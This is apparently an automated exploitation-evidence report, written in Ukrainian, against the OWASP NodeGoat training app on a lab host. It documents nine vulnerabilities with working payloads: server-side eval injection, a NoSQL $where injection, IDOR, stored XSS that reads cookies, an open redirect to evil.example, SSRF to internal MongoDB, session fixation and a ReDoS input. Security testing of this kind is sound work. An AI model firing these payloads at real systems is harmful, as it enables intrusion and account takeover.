# Докази експлуатації — vuln
Ціль: http://web:4000  Час: 2026-11-30T13:11:49.288Z

## V1 — SSJS-ін'єкція через eval() у /contributions
Запит: POST /contributions  preTax=global.rgr_1796044309352=7&afterTax=1&roth=1
Відповідь: HTTP 200
Очікуваний доказ на вразливій версії: поле приймається, вираз виконується на сервері.
Відповідь містить updateError: false

## V2 — NoSQL $where-ін'єкція через ?threshold у /allocations
Запит: GET /allocations/2?threshold=0'; return true; var _='
Відповідь: HTTP 200 | рядків таблиці: 0
Фрагмент: OWASP Node.js Goat Project Toggle navigation Retire Easy Employee Retirement Savings Management Dashboard Contributions Allocations Memos Profile Learning Resources Research Logout Profile Log Out Allocations --> Allocations Filter Assets b

## V3 — IDOR у /allocations/:userId
GET /allocations/2 (власні): HTTP 200
GET /allocations/3 (чужі):  HTTP 200 | показано ім'я user2: false

## V4 — Відсутній контроль доступу до /benefits
GET /benefits під звичайним user1: HTTP 200 (200 = доступ є)
POST /benefits (зміна дати для user2): HTTP 200

## V5 — Збережений XSS через ім'я профілю
Збережено firstName = <script>alert(document.cookie)</script>
У відповіді /dashboard тег <script> без екранування: true

## V6 — Відкрите перенаправлення у /learn
GET /learn?url=https://evil.example/phish → HTTP 302 Location: https://evil.example/phish

## V7 — SSRF у /research
Запит: GET /research?symbol=X&url=http://mongo:27017/   (внутрішня адреса стенда)
Відповідь: HTTP 200
Відповідь містить банер внутрішньої MongoDB: true
Фрагмент: The following is the stock information you requested. It looks like you are trying to access MongoDB over HTTP on the native driver port.

## V8 — Автентифікація та сесії
V8c session fixation — cookie до логіну: connect.sid=s%3A4BnIDzDySB-bitohcfbG5U3V87ZZvV5M.nf17Xb1Fb%2BghEghpUMh7CieVBVST7%2BhOLWlLVPV6wgo
                     cookie після логіну: connect.sid=s%3A4BnIDzDySB-bitohcfbG5U3V87ZZvV5M.nf17Xb1Fb%2BghEghpUMh7CieVBVST7%2BhOLWlLVPV6wgo
                     ідентифікатор змінився: false
V8b username enumeration — помилка для невідомого: alert-danger"> &times; Invalid username
                          помилка для хибного пароля: alert-danger"> &times; Invalid password

## V9 — ReDoS у валідації bankRouting (/profile)
POST /profile з bankRouting='1'x27+'!' → час відповіді: 2442 мс